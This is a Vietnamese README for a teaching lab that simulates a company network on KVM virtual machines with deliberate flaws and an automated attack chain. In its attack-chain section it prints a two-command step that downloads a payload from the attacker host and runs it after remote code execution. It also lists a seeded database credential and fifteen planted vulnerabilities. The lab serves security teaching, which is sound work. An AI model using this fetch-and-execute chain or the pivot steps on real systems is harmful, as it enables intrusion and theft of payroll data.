# SecureCorp — Lab Đánh giá An ninh mạng

Lab mô phỏng công ty giả định **SecureCorp**, dựng hoàn toàn bằng máy ảo trên
KVM/libvirt. Dùng cho học phần *Đánh giá An ninh mạng*: kịch bản tấn công
end-to-end có thể dựng lại và chạy lại bằng một lệnh.

> **Chỉ chạy trong môi trường lab cô lập.** Repo chứa mật khẩu yếu, cấu hình
> sai cố ý và chuỗi khai thác thật. Không triển khai ra Internet.

Repo gốc dùng Docker với mô hình 2 vùng (DMZ + Internal, có AD DC giả). Bản này
thay bằng:

- **Toàn bộ Docker → máy ảo KVM/libvirt** (4 VM).
- **Mô hình mạng 1 firewall + 3 LAN ngang hàng** (Web / Mail / Database). Bỏ
  vùng `internal` cùng AD DC giả — lý do ở mục "Vì sao bỏ vùng Internal".
- **Điểm vào web đổi sang php2shell** (CVE-2026-109618 / CVE-2026-109619),
  thay cho chuỗi SQLi + upload bypass cũ.

## Kiến trúc

```
attacker (máy host, 10.0.0.2)
    |
    |  securecorp-wan  10.0.0.0/24     (chỉ 443)
    |
 [ sc-fw  OPNsense 26.7 ]   10.0.0.1
    |                |                  |
 10.10.10.0/24   10.20.20.0/24   10.30.30.0/24
    |                |                  |
 sc-web           sc-mail            sc-db
 10.10.10.10      10.20.20.10        10.30.30.10
 PHP 8.4.26       Postfix/Dovecot     MariaDB
 Apache 2.4.69    Roundcube 1.6.10    company_portal + payroll
```

Ba phân đoạn trong **không có địa chỉ phía host**: đường vào duy nhất là qua
firewall. Đó chính là điều kịch bản cần chứng minh.

## Cài đặt

Yêu cầu: Linux có KVM, `libvirt`, `qemu`, `virsh`, `sshpass`, `python3`.

```bash
# 1. Mạng ảo
sudo ./lab-kvm/00-net.sh

# 2. Máy ảo — sc-web chạy Debian 13 (trixie), mail/db chạy Debian 12
sudo CLOUD_IMAGE=/tmp/debian13-cloud.qcow2 \
     ./lab-kvm/10-build-web.sh web 10.10.10.10 10.10.10.1 52:54:00:e5:a4:6e
sudo CLOUD_IMAGE=/tmp/debian12-cloud.qcow2 \
     ./lab-kvm/10-build-web.sh mail 10.20.20.10 10.20.20.1 52:54:00:e5:a4:6f
sudo CLOUD_IMAGE=/tmp/debian12-cloud.qcow2 \
     ./lab-kvm/10-build-web.sh db 10.30.30.10 10.30.30.1 52:54:00:e5:a4:70

# 3. Firewall
sudo ./lab-kvm/11-fw.sh          # cài OPNsense, gán 4 NIC
sudo ./lab-kvm/fw-rules.py       # DNAT 443->web:80, sshd, pivot rule

# 4. Cấu hình từng guest
sudo ./lab-kvm/03-php-image.sh root@10.10.10.10
./lab-kvm/99-provision.sh web    # chạy provision/web.sh trong guest
./lab-kvm/99-provision.sh mail
./lab-kvm/99-provision.sh db
```

Hoặc chạy tất cả bằng `./lab-kvm/99-build-all.sh` sau khi đã có ảnh cloud.

## Chuỗi tấn công

Muốn demo bằng tay trước lớp (gõ từng bước, thấy từng request) thì theo
`docs/DEMO-THU-CONG.md`. Dưới đây là bản chạy tự động.

```bash
# sudo is needed only for the stage-1 bootstrap: the chain downloads its payload
# with `wget -P/tmp a`, so the attacker must answer on port 80.
sudo -E python3 attack/run.py all --evidence out/evidence
python3 attack/make_report.py            # -> out/SecureCorp_Report.docx
```

| Giai đoạn | Nội dung | Kết quả |
|---|---|---|
| 0 recon | chỉ WAN 443 trả lời; 22/80/3306 bị lọc | `PASS` |
| 1 web | php2shell pre-auth RCE, giới hạn lệnh 14 byte | `uid=33(www-data)` |
| 2 firewall | SSH từ LAN vào firewall (mật khẩu yếu), rồi pivot | `uid=0(root)` |
| 3 mail | VRFY liệt kê hộp thư, IMAP cleartext, credential DB trong mail | `dbadmin/PayrollAdmin2024!` |
| 4 db | dump bảng lương + hash MD5 không salt | 4 IBAN + lương |

### Giới hạn 14 byte của php2shell

Carrier là 15 byte nên lệnh tối đa 14 ký tự. Không đủ để vừa chỉ địa chỉ vừa
chỉ đích ghi. Vì vậy chuỗi dùng hai lệnh 13 và 14 byte:

```
wget -P/tmp a      # tải payload về /tmp của tiến trình worker
sh /tmp/index*     # thực thi nó
```

Hai chi tiết bắt buộc:

- **`a` phải là tên host một ký tự.** `wget -P/tmp 10.0.0.2` dài 20 byte, không
  vừa. `provision/web.sh` thêm alias này vào `/etc/hosts` của web server — một
  alias nội bộ ngắn là thứ hợp lý để tìm thấy trên host nội bộ.
- **Worker chạy với `PrivateTmp=yes`**, nên `/tmp` của nó không trùng `/tmp` của
  hệ thống. Payload phải ghi kết quả ra webroot để đọc lại qua HTTP, và cả hai
  lệnh phải chạy trên cùng một worker.

## Tầng web: vì sao copy artifact thay vì biên dịch

Profile `php-8.4.26-bookworm-amd64` là **dấu vân tay của một bản build cụ thể**.
Tự biên dịch PHP từ source cho ra `libphp.so` khác: trên máy này `zif_system`
rơi vào `0x45a3b0` so với `0x465370` của bản tham chiếu. Lệch chừng đó là stage 3
không bao giờ chạy, và triệu chứng duy nhất là "no proof".

Vì vậy artifact được **copy, không tái tạo**:

```bash
skopeo copy --override-arch amd64 \
  docker://docker.io/library/php:8.4.26-apache oci:/var/tmp/php8426/oci:8.4.26
python3 lab-kvm/oci-extract.py /var/tmp/php8426/oci /var/tmp/php8426/rootfs
sudo ./lab-kvm/04-pack-artifact.sh      # -> artifacts/php8426-apache.tar.gz
```

Tarball đã commit vào `artifacts/` (14 MB) nên **không cần mạng và không cần
container runtime** để dựng lab. `skopeo` chỉ đọc registry; các layer được giải
nén bằng `tar`, có xử lý **whiteout** của OCI (thiếu bước này thì image còn hai
MPM và Apache từ chối khởi động).

Image là **Debian 13 / Apache 2.4.69**, `libphp.so` cần `GLIBC_2.38`, nên
`sc-web` phải là trixie. Mail và DB vẫn bookworm.

`lab-kvm/03-php-image.sh` tự suy `ZIF_OFFSET`/`DTOR_OFFSET` từ chính artifact
sắp triển khai, nên exploit không phụ thuộc hằng số nhớ từ build khác.

## Lỗ hổng cố ý

Mỗi mục là một finding trong báo cáo sinh tự động (F-01 … F-15):

| # | Lỗ hổng |
|---|---|
| F-01 | WAN 443 DNAT xuống HTTP thuần, không TLS |
| F-02 | Cách ly LAN chỉ dựa vào một thiết bị perimeter |
| F-03 | Mọi LAN SSH được vào chính firewall |
| F-04 | `PermitRootLogin yes` trên firewall |
| F-05 | Mật khẩu quản trị firewall là từ điển |
| F-06 | DB:3306 chỉ được bảo vệ bởi firewall |
| F-07 | Postfix open relay |
| F-08 | VRFY bật → liệt kê hộp thư |
| F-09 | SMTP/IMAP/POP3 không TLS |
| F-10 | Dùng lại mật khẩu giữa portal và mail |
| F-11 | Credential DB nằm plaintext trong hộp thư |
| F-12 | Lộ phiên bản PHP/Apache |
| F-13 | `display_errors = On` |
| F-14 | MD5 không salt |
| F-15 | php2shell — use-after-free trong `session.upload_progress` |

## Vì sao bỏ vùng Internal

Thiết kế gốc có vùng `internal` chỉ để chứa một AD DC giả (`nc -l 389`), rồi
bịa lỗ hổng "DMZ → Internal port 389 mở" để biện minh cho bước pivot. Đó là
điểm gượng nhất của khung cũ: lỗ hổng tồn tại chỉ vì kịch bản cần nó.

Mô hình thay thế bỏ hẳn vùng đó. Ba LAN ngang hàng, không vùng nào được ưu
tiên. Kẻ tấn công vào được web, rồi **buộc phải** chiếm firewall để đi tiếp —
vì firewall là thiết bị duy nhất định tuyến giữa các phân đoạn. Lý do kỹ thuật
tự nhiên, không cần bịa.

## Cấu trúc repo

```
artifacts/            artifact nhị phân đã ghim (offline build)
  php8426-apache.tar.gz       PHP 8.4.26 + Apache 2.4.69 từ image chính thức
  roundcubemail-1.6.10-*.tar.gz
attack/               orchestrator + exploit + sinh báo cáo
  run.py                      5 giai đoạn, ghi evidence
  php2shell-lab.py            driver php2shell theo profile shipped
  payload/index.html          payload cho bootstrap 14 byte
  make_report.py              sinh .docx
  php2shell/                  toolkit + profile đã hiệu chuẩn
db/init.sql           schema + seed (company_portal + payroll)
etc/                  cấu hình Postfix/Dovecot
html/                 web app SecureCorp (giữ nguyên từ repo gốc)
lab-kvm/              dựng hạ tầng (mạng, VM, firewall, artifact)
provision/            cấu hình bên trong từng guest
out/                  evidence + báo cáo sinh ra (không commit)
```

## Trạng thái

Đã chạy thật, verify sau khi reboot cả 4 VM: **5/5 giai đoạn PASS**.

Đã bỏ qua (ghi rõ để không ai tưởng đã làm): chưa khai thác Roundcube
CVE-2025-49113 (mới ở mức "reachable, HTTP 200"); báo cáo chưa có ảnh chụp màn
hình.

## Ghi công

- Khung lab gốc: `hoanganh0955/Cybersec-Evaluation-Project`.
- Toolkit khai thác: `devploit/php2shell` (kèm trong `attack/php2shell/`, giấy
  phép theo `attack/php2shell/LICENSE`).
- Web app SecureCorp: giữ nguyên từ repo gốc (`html/`).
